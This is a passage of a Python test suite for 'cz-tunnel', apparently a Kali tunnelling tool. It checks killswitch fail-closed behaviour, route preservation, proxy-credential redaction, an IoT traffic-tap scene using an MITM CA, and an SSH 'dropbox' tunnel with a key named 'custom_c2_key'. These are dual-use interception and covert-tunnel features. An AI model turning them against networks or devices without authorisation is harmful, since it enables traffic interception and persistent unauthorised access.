                        "198.51.100.0/24": ["198.51.100.0/24", "via", "192.168.1.254", "dev", "wlan0"],
                    },
                },
                "-6": {"main": {}},
            },
            "nft_table": None,
            "ip_forward": "0",
        }
        net_state_file.write_text(json.dumps(seeded_net, indent=2) + "\n", encoding="utf-8")
        ip_fwd_file = self.base / "proc_ip_forward"
        ip_fwd_file.write_text("0\n", encoding="utf-8")
        (self.sys_net / "lan0").mkdir(exist_ok=True)
        extra = {
            "CZ_TUNNEL_FAKE_NET_STATE": str(net_state_file),
            "CZ_TUNNEL_PROC_IP_FORWARD": str(ip_fwd_file),
        }

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "owner-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(allowed_ips="10.200.0.0/24"),
            extra_env=extra,
        )

        # 1. Occupied IPv6 rule priority 155 MUST be rejected without mutating network state!
        r_v6_conflict = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--profile",
            "owner-wg",
            "--storage",
            "ephemeral",
            extra_env={**extra, "CZ_TUNNEL_FOREIGN_RULE_PRIOS_V6": "155"},
        )
        self.assertNotEqual(r_v6_conflict.returncode, 0)
        self.assertIn("IPv6 routing rule priorities", r_v6_conflict.stderr)
        self.assertEqual(json.loads(net_state_file.read_text(encoding="utf-8")), seeded_net)

        # 2. Unowned `default` route in table 155 MUST be rejected without overwriting table 155!
        with_foreign_155_default = json.loads(json.dumps(seeded_net))
        with_foreign_155_default["routes"]["-4"]["155"]["default"] = ["default", "dev", "wlan0"]
        net_state_file.write_text(json.dumps(with_foreign_155_default, indent=2) + "\n", encoding="utf-8")
        r_tbl_conflict = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--profile",
            "owner-wg",
            "--storage",
            "ephemeral",
            extra_env=extra,
        )
        self.assertNotEqual(r_tbl_conflict.returncode, 0)
        self.assertIn("table 155", r_tbl_conflict.stderr)
        self.assertEqual(json.loads(net_state_file.read_text(encoding="utf-8")), with_foreign_155_default)
        net_state_file.write_text(json.dumps(seeded_net, indent=2) + "\n", encoding="utf-8")

        # 3. Unsuccessful IPv6 additions (`ip -6` failing with check=False) MUST NOT record fake ownership!
        (self.run_dir / ".net_ops.jsonl").unlink(missing_ok=True)
        r_v6_unavail = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--profile",
            "owner-wg",
            "--storage",
            "ephemeral",
            extra_env={**extra, "CZ_TUNNEL_FAKE_NET_FAIL_MATCH": "/usr/sbin/ip -6"},
        )
        self.assertEqual(r_v6_unavail.returncode, 0, r_v6_unavail.stderr)
        st_no_v6 = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertEqual(st_no_v6["owned"]["rule_prios_v6"], [])
        self.assertEqual(st_no_v6["owned"]["route_tables_v6"], [])
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        ops_no_v6 = [" ".join(a) for a in self._read_net_ops()]
        self.assertFalse(any("ip -6 rule del" in c or "route flush" in c for c in ops_no_v6), ops_no_v6)
        self.assertEqual(json.loads(net_state_file.read_text(encoding="utf-8")), seeded_net)

        # 4. Pre-existing `10.55.0.2/32` route in `main` and unrelated `198.51.100.0/24` in table 155
        #    are preserved across activation, portal-grace refresh, expiration, and teardown!
        self.assertEqual(
            self.run_cli(
                "up",
                "--scene",
                "sidekick",
                "--scope",
                "global-tun",
                "--engine",
                "hev",
                "--upstream",
                "socks5://10.55.0.2:1080",
                "--killswitch",
                "strict",
                "--storage",
                "ephemeral",
                extra_env=extra,
            ).returncode,
            0,
        )
        during_tun = json.loads(net_state_file.read_text(encoding="utf-8"))
        self.assertEqual(during_tun["routes"]["-4"]["main"]["10.55.0.2/32"], ["10.55.0.2/32", "dev", "usb0"])
        self.assertEqual(
            during_tun["routes"]["-4"]["155"]["198.51.100.0/24"],
            ["198.51.100.0/24", "via", "192.168.1.254", "dev", "wlan0"],
        )
        self.assertEqual(self.run_cli("portal-grace", "--seconds", "30", extra_env=extra).returncode, 0)
        st_pg = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        st_pg["portal_grace_until"] = int(time.time()) - 1
        self.replace_state(st_pg)
        self.assertEqual(self.run_cli("_portal-grace-watch", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertEqual(json.loads(net_state_file.read_text(encoding="utf-8")), seeded_net)

        # 5. Pre-existing `10.200.0.0/24` route in `main` overwritten by `dropbox` is restored verbatim on `down`!
        self.assertEqual(
            self.run_cli("up", "--scene", "dropbox", "--profile", "owner-wg", "--storage", "ephemeral", extra_env=extra).returncode,
            0,
        )
        self.assertEqual(
            json.loads(net_state_file.read_text(encoding="utf-8"))["routes"]["-4"]["main"]["10.200.0.0/24"],
            ["10.200.0.0/24", "dev", "wg0"],
        )
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertEqual(json.loads(net_state_file.read_text(encoding="utf-8")), seeded_net)

    def test_unprivileged_vs_privileged_status_persisted_state_and_hud_parity(self) -> None:
        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "status-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
        )
        self.assertEqual(
            self.run_cli("up", "--scene", "shield", "--profile", "status-wg", "--storage", "ephemeral").returncode,
            0,
        )

        def read_all_four_surfaces(unpriv_extra: dict[str, str]) -> tuple[dict[str, Any], dict[str, Any], dict[str, Any], str]:
            r_unpriv = self.run_cli("status", "--json", extra_env=unpriv_extra)
            self.assertEqual(r_unpriv.returncode, 0, r_unpriv.stderr)
            unpriv_st = json.loads(r_unpriv.stdout)
            r_unpriv_badge = self.run_cli("status", "--badge", extra_env=unpriv_extra)
            self.assertEqual(r_unpriv_badge.stdout.strip(), unpriv_st["badge"])

            r_priv = self.run_cli("status", "--json", extra_env={k: v for k, v in unpriv_extra.items() if k in ("CZ_TUNNEL_FAKE_MISSING_IFACES",)})
            self.assertEqual(r_priv.returncode, 0, r_priv.stderr)
            priv_st = json.loads(r_priv.stdout)

            persisted = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            # HUD (`czctl` read_live_state) reads `badge` directly from persisted state.json
            hud_badge = str(persisted.get("badge") or "")
            return unpriv_st, priv_st, persisted, hud_badge

        # 1. Healthy operation + Permission denial (`nft` and `wg` returning EPERM as user `kali`):
        #    MUST report WG (never a false KILL!), matching privileged CLI, state.json, and HUD!
        perm_denied_env = {
            "CZ_TUNNEL_SIMULATE_UNPRIVILEGED": "1",
            "CZ_TUNNEL_FAKE_PERM_DENIED": "nft,wg",
            "CZ_TUNNEL_NO_SUDO_RECONCILE": "1",
        }
        unpriv_ok, priv_ok, persisted_ok, hud_ok = read_all_four_surfaces(perm_denied_env)
        self.assertEqual(unpriv_ok["status"], "up")
        self.assertEqual(unpriv_ok["badge"], "WG")
        self.assertEqual(priv_ok["badge"], "WG")
        self.assertEqual(persisted_ok["badge"], "WG")
        self.assertEqual(hud_ok, "WG")

        # 2. Confirmed worker/interface loss WITHOUT privileged hold establishment (`sudo -n` unavailable):
        #    unprivileged status MUST NOT report KILL before a hold is actually established!
        unpriv_loss_no_sudo = {
            "CZ_TUNNEL_SIMULATE_UNPRIVILEGED": "1",
            "CZ_TUNNEL_FAKE_PERM_DENIED": "nft,wg",
            "CZ_TUNNEL_FAKE_MISSING_IFACES": "wg0",
            "CZ_TUNNEL_NO_SUDO_RECONCILE": "1",
        }
        r_unpriv_no_hold = self.run_cli("status", "--json", extra_env=unpriv_loss_no_sudo)
        self.assertEqual(r_unpriv_no_hold.returncode, 0)
        st_no_hold = json.loads(r_unpriv_no_hold.stdout)
        self.assertNotEqual(st_no_hold["status"], "killswitch-hold")
        self.assertNotEqual(st_no_hold["badge"], "KILL")
        self.assertEqual(st_no_hold["status"], "degraded")
        self.assertEqual(st_no_hold["badge"], "ERR")

        # 3. Confirmed worker/interface loss WITH privileged `_reconcile` helper (`czctl-helpers` sudoers grant):
        #    hold IS established in nftables.conf + state.json, and ALL FOUR surfaces agree on KILL!
        unpriv_loss_with_reconcile = {
            "CZ_TUNNEL_SIMULATE_UNPRIVILEGED": "1",
            "CZ_TUNNEL_FAKE_PERM_DENIED": "nft,wg",
            "CZ_TUNNEL_FAKE_MISSING_IFACES": "wg0",
            "CZ_TUNNEL_ALLOW_SANDBOX_PRIV_RECONCILE": "1",
        }
        unpriv_k, priv_k, persisted_k, hud_k = read_all_four_surfaces(unpriv_loss_with_reconcile)
        self.assertEqual(unpriv_k["status"], "killswitch-hold")
        self.assertEqual(unpriv_k["badge"], "KILL")
        self.assertEqual(priv_k["status"], "killswitch-hold")
        self.assertEqual(priv_k["badge"], "KILL")
        self.assertEqual(persisted_k["status"], "killswitch-hold")
        self.assertEqual(persisted_k["badge"], "KILL")
        self.assertEqual(hud_k, "KILL")
        self.assertIn("dport { 53, 853 } drop", (self.run_dir / "nftables.conf").read_text(encoding="utf-8"))

    def test_strict_replacement_and_rollback_with_hostname_vpn_profiles(self) -> None:
        dns_file = self.base / "fake_dns_hostnames.json"
        dns_file.write_text(
            json.dumps(
                {
                    "online": True,
                    "block_under_killswitch_hold": True,
                    "hosts": {
                        "wg1.vpn.example": "198.51.100.11",
                        "wg2.vpn.example": "198.51.100.22",
                        "socks.vpn.example": "198.51.100.33",
                    },
                    "queries": [],
                }
            ),
            encoding="utf-8",
        )
        dns_env = {"CZ_TUNNEL_FAKE_DNS_FILE": str(dns_file)}

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "wg-host-1",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(endpoint="wg1.vpn.example:51820"),
            extra_env=dns_env,
        )
        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "wg-host-2",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(endpoint="wg2.vpn.example:51820"),
            extra_env=dns_env,
        )

        # 1. Initial bring-up resolves wg1.vpn.example and writes numeric Endpoint into workers/wg0.conf
        r_up1 = self.run_cli("up", "--scene", "shield", "--profile", "wg-host-1", "--storage", "ephemeral", extra_env=dns_env)
        self.assertEqual(r_up1.returncode, 0, r_up1.stderr)
        self.assertIn("Endpoint = 198.51.100.11:51820", (self.run_dir / "workers" / "wg0.conf").read_text(encoding="utf-8"))

        # 2. Strict replacement `wg-host-1 -> wg-host-2`: DNS goes offline as soon as teardown_locked holds killswitch,
        #    yet preflight cache + numeric Endpoint rewrite completes activation with strict protection continuously active!
        (self.run_dir / ".net_ops.jsonl").unlink(missing_ok=True)
        r_up2 = self.run_cli("up", "--scene", "shield", "--profile", "wg-host-2", "--storage", "ephemeral", extra_env=dns_env)
        self.assertEqual(r_up2.returncode, 0, r_up2.stderr)
        self.assertIn("Endpoint = 198.51.100.22:51820", (self.run_dir / "workers" / "wg0.conf").read_text(encoding="utf-8"))
        ops_rep = [" ".join(a) for a in self._read_net_ops()]
        self.assertFalse(any("nft delete table inet cz_tunnel" in c for c in ops_rep), "Strict protection dropped during replacement!")

        # 3. Failed replacement `wg-host-2 -> socks.vpn.example` (worker start failure AFTER strict hold installed):
        #    rollback restores `wg-host-2` even when external DNS is completely offline (`online=False` after preflight)!
        r_fail_rep = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--engine",
            "hev",
            "--upstream",
            "socks5://socks.vpn.example:1080",
            "--storage",
            "ephemeral",
            extra_env={**dns_env, "CZ_TUNNEL_FAKE_FAIL_UNITS": "cz-tunnel-hev@shield.service"},
        )
        self.assertNotEqual(r_fail_rep.returncode, 0)
        st_rb = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertTrue(st_rb["active"])
        self.assertEqual(st_rb["profile"], "wg-host-2")
        self.assertEqual(st_rb["badge"], "WG")
        self.assertIn("Endpoint = 198.51.100.22:51820", (self.run_dir / "workers" / "wg0.conf").read_text(encoding="utf-8"))

        dns_log = json.loads(dns_file.read_text(encoding="utf-8"))
        self.assertTrue(all(q["ok"] for q in dns_log["queries"]), f"Unexpected post-teardown DNS lookup under hold: {dns_log['queries']}")

    def test_http_proxy_import_and_cross_scene_reuse(self) -> None:
        # 1. Import via stdin, uri, and file across USB HTTP, non-USB HTTP, authenticated HTTPS, and SOCKS5
        r_usb = self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "usb-http",
            "--storage",
            "ephemeral",
            stdin_text="http://10.55.0.2:8080\n",
        )
        self.assertEqual(r_usb.returncode, 0, r_usb.stderr)

        r_lan_http = self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "lan-http",
            "--storage",
            "ephemeral",
            "--json",
            stdin_text="http://192.0.2.20:8080\n",
        )
        self.assertEqual(r_lan_http.returncode, 0, r_lan_http.stderr)
        lan_meta = json.loads(r_lan_http.stdout)
        self.assertEqual(lan_meta["scene"], "surgical")
        self.assertEqual(lan_meta["engine"], "none")

        uri_file = self.base / "https-proxy.uri"
        uri_file.write_text("https://bob:s3cr3t@198.51.100.88:8443\n", encoding="utf-8")
        r_https = self.run_cli("import", "--from", "file", str(uri_file), "--name", "corp-https", "--storage", "persistent")
        self.assertEqual(r_https.returncode, 0, r_https.stderr)

        r_s5 = self.run_cli("import", "--from", "uri", "socks5://192.0.2.20:1080", "--name", "lan-s5", "--storage", "ephemeral")
        self.assertEqual(r_s5.returncode, 0, r_s5.stderr)

        # 2. Listing redacts credentials and preserves compatible defaults; strict schema still rejects invalid combos
        r_list = self.run_cli("list-profiles", "--json")
        self.assertEqual(r_list.returncode, 0, r_list.stderr)
        self.assertNotIn("s3cr3t", r_list.stdout)
        listed = {item["name"]: item for item in json.loads(r_list.stdout)}
        self.assertEqual(set(listed.keys()), {"usb-http", "lan-http", "corp-https", "lan-s5"})
        self.assertEqual(listed["usb-http"]["scene"], "sidekick")
        self.assertEqual(listed["lan-http"]["scene"], "surgical")
        self.assertEqual(listed["lan-s5"]["scene"], "shield")

        bad_json = json.dumps({"schema": 1, "name": "bad-rs", "engine": "redsocks", "scene": "shield", "upstream": "http://192.0.2.20:8080"})
        r_bad = self.run_cli("import", "--from", "stdin", "--name", "bad-rs", stdin_text=bad_json)
        self.assertNotEqual(r_bad.returncode, 0)

        # 3. Reusable selection of imported non-USB HTTP profile across default (surgical), sidekick, and iot-tap
        self.assertEqual(self.run_cli("up", "--profile", "lan-http").returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "PX")
        self.assertIn("http 192.0.2.20 8080", (self.run_dir / "proxychains.conf").read_text(encoding="utf-8"))

        self.assertEqual(self.run_cli("up", "--scene", "sidekick", "--profile", "lan-http").returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "HPRX")
        self.assertIn('export HTTP_PROXY="http://192.0.2.20:8080"', (self.run_dir / "proxy.env").read_text(encoding="utf-8"))

        (self.sys_net / "lan0").mkdir(exist_ok=True)
        self.assertEqual(self.run_cli("up", "--scene", "iot-tap", "--profile", "lan-http").returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "TAP")
        rs_conf = (self.run_dir / "workers" / "redsocks-iot-tap.conf").read_text(encoding="utf-8")
        self.assertIn("type = http-connect;", rs_conf)
        self.assertIn("ip = 192.0.2.20;", rs_conf)
        self.assertEqual(self.run_cli("down").returncode, 0)

    def test_iot_tap_quic_reject_gateway_ordering_and_redsocks_http_connect(self) -> None:
        (self.sys_net / "lan0").mkdir(exist_ok=True)
        ca_file = self.base / "mitm-ca.crt"
        ca_file.write_text("-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n", encoding="utf-8")

        for eng, upstream in (("hev", "socks5://192.0.2.50:1080"), ("redsocks", "http://192.0.2.50:8080")):
            r_up = self.run_cli(
                "up",
                "--scene",
                "iot-tap",
                "--engine",
                eng,
                "--upstream",
                upstream,
                "--ca-cert",
                str(ca_file),
            )
            self.assertEqual(r_up.returncode, 0, r_up.stderr)
            nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")

            mangle_rules = chain_rules(nft_txt, "prerouting_mangle")
            idx_dhcp = next(i for i, r in enumerate(mangle_rules) if "udp dport 67 accept" in r)
            idx_ca = next(i for i, r in enumerate(mangle_rules) if "tcp dport 8088 accept" in r)
            idx_dns = next(i for i, r in enumerate(mangle_rules) if "th dport 53" in r and "accept" in r)
            idx_gw = next(i for i, r in enumerate(mangle_rules) if "ip daddr 10.66.0.1 accept" in r)
            idx_rfc1918 = next(
                i for i, r in enumerate(mangle_rules) if "10.0.0.0/8" in r and "169.254.0.0/16" in r and "drop" in r
            )
            self.assertLess(idx_dhcp, idx_rfc1918)
            self.assertLess(idx_ca, idx_rfc1918)
            self.assertLess(idx_dns, idx_rfc1918)
            self.assertLess(idx_gw, idx_rfc1918)
            if eng == "hev":
                self.assertIn("meta mark set 0x66 accept", mangle_rules[idx_dns])

            in_rules = chain_rules(nft_txt, "input_guard")
            self.assertTrue(
                any('iifname "lan0" udp dport { 443, 853 } reject with icmpx type port-unreachable' in r for r in in_rules)
            )
            fwd_rules = chain_rules(nft_txt, "forward_guard")
            idx_quic = next(
                i
                for i, r in enumerate(fwd_rules)
                if 'iifname "lan0" udp dport { 443, 853 } reject with icmpx type port-unreachable' in r
            )
            idx_fwd_rfc = next(
                i
                for i, r in enumerate(fwd_rules)
                if 'iifname "lan0"' in r and "10.0.0.0/8" in r and "169.254.0.0/16" in r and "drop" in r
            )
            if eng == "hev":
                idx_tun66 = next(i for i, r in enumerate(fwd_rules) if 'iifname "lan0" oifname "tun66" accept' in r)
                self.assertLess(idx_quic, idx_tun66)
                self.assertLess(idx_fwd_rfc, idx_tun66)
                # Ensure virtual mapdns 198.18.0.2 is NOT inside the dropped RFC1918/link-local blocks
                mapdns_ip = ipaddress.ip_address("198.18.0.2")
                for cidr in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "169.254.0.0/16"):
                    self.assertNotIn(mapdns_ip, ipaddress.ip_network(cidr))
            else:
                rs_txt = (self.run_dir / "workers" / "redsocks-iot-tap.conf").read_text(encoding="utf-8")
                self.assertIn("type = http-connect;", rs_txt)
                self.assertNotIn("http-relay", rs_txt)
                dstnat_rules = chain_rules(nft_txt, "prerouting_dstnat")
                self.assertTrue(any("th dport 53 dnat ip to 10.66.0.1:53" in r for r in dstnat_rules))

            self.assertEqual(self.run_cli("down").returncode, 0)

    def test_dropbox_ssh_headless_key_staging_known_hosts_and_unit_flags(self) -> None:
        ssh_unit = (REPO_ROOT / "overlays" / "systemd" / "cz-tunnel-ssh@.service").read_text(encoding="utf-8")
        for opt in (
            "-NT",
            "-o BatchMode=yes",
            "-o ServerAliveInterval=20",
            "-o ServerAliveCountMax=3",
            "-o ExitOnForwardFailure=yes",
        ):
            self.assertIn(opt, ssh_unit)

        fake_root = self.base / "fake-root"
        fake_kali = self.base / "fake-kali"
        (fake_root / ".ssh").mkdir(parents=True, mode=0o700)
        (fake_kali / ".ssh").mkdir(parents=True, mode=0o700)
        sample_key = "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAA=\n-----END OPENSSH PRIVATE KEY-----\n"
        (fake_kali / ".ssh" / "id_ed25519").write_text(sample_key, encoding="utf-8")
        (fake_kali / ".ssh" / "id_ed25519").chmod(0o600)
        (fake_kali / ".ssh" / "known_hosts").write_text("203.0.113.50 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA\n", encoding="utf-8")

        # 1. Empty /root/.ssh falls back to /home/kali/.ssh, stages 0600 key & writable known_hosts into /run/cz-tunnel/workers
        ssh_env = {"CZ_TUNNEL_SSH_SEARCH_HOMES": f"{fake_root}:{fake_kali}"}
        r_db = self.run_cli(
            "up",
            "--scene",
            "dropbox",
            "--engine",
            "ssh",
            "--upstream",
            "ssh://op@203.0.113.50:22",
            "--storage",
            "persistent",
            extra_env=ssh_env,
        )
        self.assertEqual(r_db.returncode, 0, r_db.stderr)
        ssh_cfg = (self.run_dir / "workers" / "ssh-dropbox.config").read_text(encoding="utf-8")
        staged_key = self.run_dir / "workers" / "ssh-dropbox-id_0.key"
        staged_kh = self.run_dir / "workers" / "known_hosts"
        self.assertTrue(staged_key.is_file())
        self.assertEqual(staged_key.stat().st_mode & 0o777, 0o600)
        self.assertIn(f"IdentityFile {staged_key}", ssh_cfg)
        self.assertIn("IdentitiesOnly yes", ssh_cfg)
        self.assertIn(f"UserKnownHostsFile {staged_kh}", ssh_cfg)
        self.assertIn("StrictHostKeyChecking accept-new", ssh_cfg)
        self.assertIn("203.0.113.50 ssh-ed25519", staged_kh.read_text(encoding="utf-8"))

        # 2. Explicit --ssh-key and --ssh-known-hosts enforce StrictHostKeyChecking yes
        explicit_key = self.base / "custom_c2_key"
        explicit_kh = self.base / "custom_c2_kh"
        explicit_key.write_text(sample_key, encoding="utf-8")
        explicit_key.chmod(0o600)
        explicit_kh.write_text("198.51.100.77 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5BBBB\n", encoding="utf-8")
        r_pin = self.run_cli(
            "up",
            "--scene",
            "dropbox",
            "--engine",
            "ssh",
            "--upstream",
            "ssh://op@198.51.100.77:2222",
            "--ssh-key",
            str(explicit_key),
            "--ssh-known-hosts",
            str(explicit_kh),
        )
        self.assertEqual(r_pin.returncode, 0, r_pin.stderr)
        pin_cfg = (self.run_dir / "workers" / "ssh-dropbox.config").read_text(encoding="utf-8")
        self.assertIn("StrictHostKeyChecking yes", pin_cfg)
        self.assertIn(f"IdentityFile {self.run_dir / 'workers' / 'ssh-dropbox.key'}", pin_cfg)
        self.assertEqual(self.run_cli("down").returncode, 0)

    def test_sidekick_live_env_sync_and_subshell_unset(self) -> None:
        shell_env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "CZ_TUNNEL_RUN_DIR": str(self.run_dir),
            "HOME": str(self.base),
        }
        pe = self.run_dir / "proxy.env"
        self.run_dir.mkdir(parents=True, exist_ok=True)
        # Write proxy.env via real sidekick activation, verify interactive bash & inherited child shell auto-sync and auto-unset
        (self.sys_net / "usb0").mkdir(exist_ok=True)
        self.assertEqual(
            self.run_cli("up", "--scene", "sidekick", "--upstream", "http://10.55.0.2:7890").returncode,
            0,
        )
        self.assertTrue(pe.is_file())
        script = f"""
set -e
. "{PROFILE_D_SH}"
_cz_tunnel_precmd
[ "$HTTP_PROXY" = "http://10.55.0.2:7890" ]
[ "$HTTPS_PROXY" = "http://10.55.0.2:7890" ]
[ "$ALL_PROXY" = "http://10.55.0.2:7890" ]
[ "$CZ_TUNNEL_ENV_ACTIVE" = "1" ]
rm -f "{pe}"
# Even a child shell that only inherited HTTP_PROXY + CZ_TUNNEL_ENV_ACTIVE clears stale proxy vars immediately:
bash -c '. "{PROFILE_D_SH}"; [ -z "${{HTTP_PROXY:-}}" ] && [ -z "${{ALL_PROXY:-}}" ] && [ -z "${{CZ_TUNNEL_ENV_ACTIVE:-}}" ]'
_cz_tunnel_precmd
[ -z "${{HTTP_PROXY:-}}" ]
[ -z "${{HTTPS_PROXY:-}}" ]
[ -z "${{ALL_PROXY:-}}" ]
[ -z "${{http_proxy:-}}" ]
[ -z "${{NO_PROXY:-}}" ]
[ -z "${{CZ_TUNNEL_ENV_ACTIVE:-}}" ]
"""
        res = subprocess.run(["/bin/bash", "-i", "-c", script], env=shell_env, capture_output=True, text=True, check=False)
        self.assertEqual(res.returncode, 0, f"stdout={res.stdout}\nstderr={res.stderr}")
        self.run_cli("down")

    def test_docs_tunnel_cli_flags_match_help_and_switch_table(self) -> None:
        doc_path = REPO_ROOT / "docs" / "tunnel.md"
        doc_txt = doc_path.read_text(encoding="utf-8")

        # 1. Collect every flag advertised by `cz-tunnel --help` and all public subcommand `--help` outputs
        help_blobs = [self.run_cli("--help").stdout]
        for subcmd in ("up", "down", "status", "verify", "import", "list-profiles", "portal-grace"):
            r_h = self.run_cli(subcmd, "--help")
            self.assertEqual(r_h.returncode, 0, r_h.stderr)
            help_blobs.append(r_h.stdout)
        cli_help_flags = set(re.findall(r"--[a-z][a-z0-9-]*", "\n".join(help_blobs)))

        # 2. Extract the Command-Line Reference and Switches table from docs/tunnel.md
        ref_sec = doc_txt.split("## Command-Line Reference and Switches", 1)[1].split("\n## ", 1)[0]
        table_lines = [ln for ln in ref_sec.splitlines() if ln.strip().startswith("|")]
        table_flags = set(re.findall(r"--[a-z][a-z0-9-]*", "\n".join(table_lines)))
        self.assertTrue(table_flags, "No flags parsed from Command-Line Reference and Switches table")

        # Every flag documented in the switch table must exist in cz-tunnel --help
        self.assertEqual(table_flags - cli_help_flags, set())

        # 3. Every flag used on a `cz-tunnel` invocation inside docs/tunnel.md must exist in both --help and the table
        example_flags: set[str] = set()
        for block in re.findall(r"```bash\n(.*?)```", doc_txt, flags=re.S):
            for ln in block.splitlines():
                stripped = ln.strip()
                if stripped.startswith("#") or "cz-tunnel" not in stripped:
                    continue
                after_cmd = stripped.split("cz-tunnel", 1)[1]
                for fl in re.findall(r"--[a-z][a-z0-9-]*", after_cmd):
                    example_flags.add(fl)
        self.assertTrue(example_flags)
        self.assertEqual(example_flags - cli_help_flags, set(), f"Doc flags missing from CLI --help: {example_flags - cli_help_flags}")
        self.assertEqual(example_flags - table_flags, set(), f"Doc example flags missing from reference table: {example_flags - table_flags}")

    def test_portal_grace_enospc_transactional_never_fails_open(self) -> None:
        net_state_file = self.base / "fake_net_portal_enospc.json"
        net_state_file.write_text(
            json.dumps(
                {
                    "ifaces": {
                        "lo": {"addrs": ["127.0.0.1/8"], "up": True},
                        "wlan0": {"addrs": ["192.168.1.50/24"], "up": True},
                        "usb0": {"addrs": ["10.55.0.1/24"], "up": True},
                    },
                    "rules": {"-4": [], "-6": []},
                    "routes": {"-4": {"main": {}}, "-6": {"main": {}}},
                    "nft_table": None,
                    "ip_forward": "0",
                }
            ),
            encoding="utf-8",
        )
        fake_resolv = self.base / "etc-resolv-enospc.conf"
        fake_resolv.write_text("nameserver 192.168.1.1\n", encoding="utf-8")
        base_env = {
            "CZ_TUNNEL_FAKE_NET_STATE": str(net_state_file),
            "CZ_TUNNEL_RESOLV_CONF": str(fake_resolv),
            "CZ_TUNNEL_FAKE_SPAWN_WATCHER": "1",
            "CZ_TUNNEL_PORTAL_POLL_INTERVAL": "0.2",
            "CZ_TUNNEL_PORTAL_MIN_WAIT": "999",
        }

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "enospc-wg",
            "--storage",
            "persistent",
            stdin_text=self._sample_wg_conf(),
            extra_env=base_env,
        )
        self.assertEqual(
            self.run_cli("up", "--scene", "shield", "--profile", "enospc-wg", extra_env=base_env).returncode,
            0,
        )

        def assert_strict_up_intact(context: str) -> None:
            st = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            self.assertTrue(st["active"], f"{context}: state unexpectedly inactive: {st}")
            self.assertEqual(st["status"], "up", f"{context}: status not 'up': {st}")
            self.assertEqual(st["badge"], "WG", f"{context}: badge not 'WG': {st}")
            self.assertIsNone(st["portal_grace_until"], f"{context}: grace deadline leaked: {st}")
            self.assertEqual(st["switches"]["dns"], "tunnel-strict", f"{context}: dns mode not strict: {st}")

            nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
            out_rules = chain_rules(nft_txt, "output_guard")
            self.assertTrue(any('oifname { "lo", "usb0" } accept' in r for r in out_rules), f"{context}: {out_rules}")
            self.assertTrue(any("ip daddr 10.55.0.0/24 accept" in r for r in out_rules), f"{context}: {out_rules}")
            self.assertTrue(any("dport { 53, 853 } drop" in r for r in out_rules), f"{context}: {out_rules}")
            self.assertTrue(
                any('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop' in r for r in out_rules),
                f"{context}: {out_rules}",
            )

            fn_st = json.loads(net_state_file.read_text(encoding="utf-8"))
            prios_v4 = [int(r["priority"]) for r in fn_st["rules"]["-4"]]
            self.assertIn(155, prios_v4, f"{context}: tunnel default rule prio 155 missing: {prios_v4}")
            self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"), context)
            self.assertFalse(
                (self.run_dir / ".fake-portal-watcher.pid").exists(),
                f"{context}: portal watcher PID left behind",
            )

        assert_strict_up_intact("baseline")

        # Boundaries A/B/C: Simulate /run ENOSPC at every atomic_write step during `cz-tunnel portal-grace`:
        #   budget=0 -> fails at initial deadline write_state (before watcher or any dataplane relaxation)
        #   budget=1 -> fails while spawning watcher PID file
        #   budget=2 -> fails while staging portal-grace nftables.conf
        #   budget=3 -> fails at final post-relaxation write_state AFTER routing, DNS, and nftables relaxed!
        for budget in ("0", "1", "2", "3"):
            r_fail = self.run_cli(
                "portal-grace",
                "--seconds",
                "120",
                extra_env={**base_env, "CZ_TUNNEL_FAKE_ENOSPC_AFTER": budget},
            )
            self.assertNotEqual(r_fail.returncode, 0, f"budget={budget} unexpectedly succeeded")
            self.assertIn("cz-tunnel:", r_fail.stderr)
            self.assertNotIn("Traceback", r_fail.stderr)
            assert_strict_up_intact(f"budget={budget}")

        # Boundary D: Post-relaxation ENOSPC + foreign rule conflict blocking prio 155 restoration
        # MUST fail closed into verified KILL (never fail open!), even while /run remains full!
        r_double_fault = self.run_cli(
            "portal-grace",
            "--seconds",
            "120",
            extra_env={
                **base_env,
                "CZ_TUNNEL_FAKE_ENOSPC_AFTER": "3",
                "CZ_TUNNEL_FOREIGN_RULE_PRIOS": "155",
            },
        )
        self.assertNotEqual(r_double_fault.returncode, 0)
        st_kill = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertFalse(st_kill["active"])
        self.assertEqual(st_kill["status"], "killswitch-hold")
        self.assertEqual(st_kill["badge"], "KILL")
        self.assertIsNone(st_kill["portal_grace_until"])
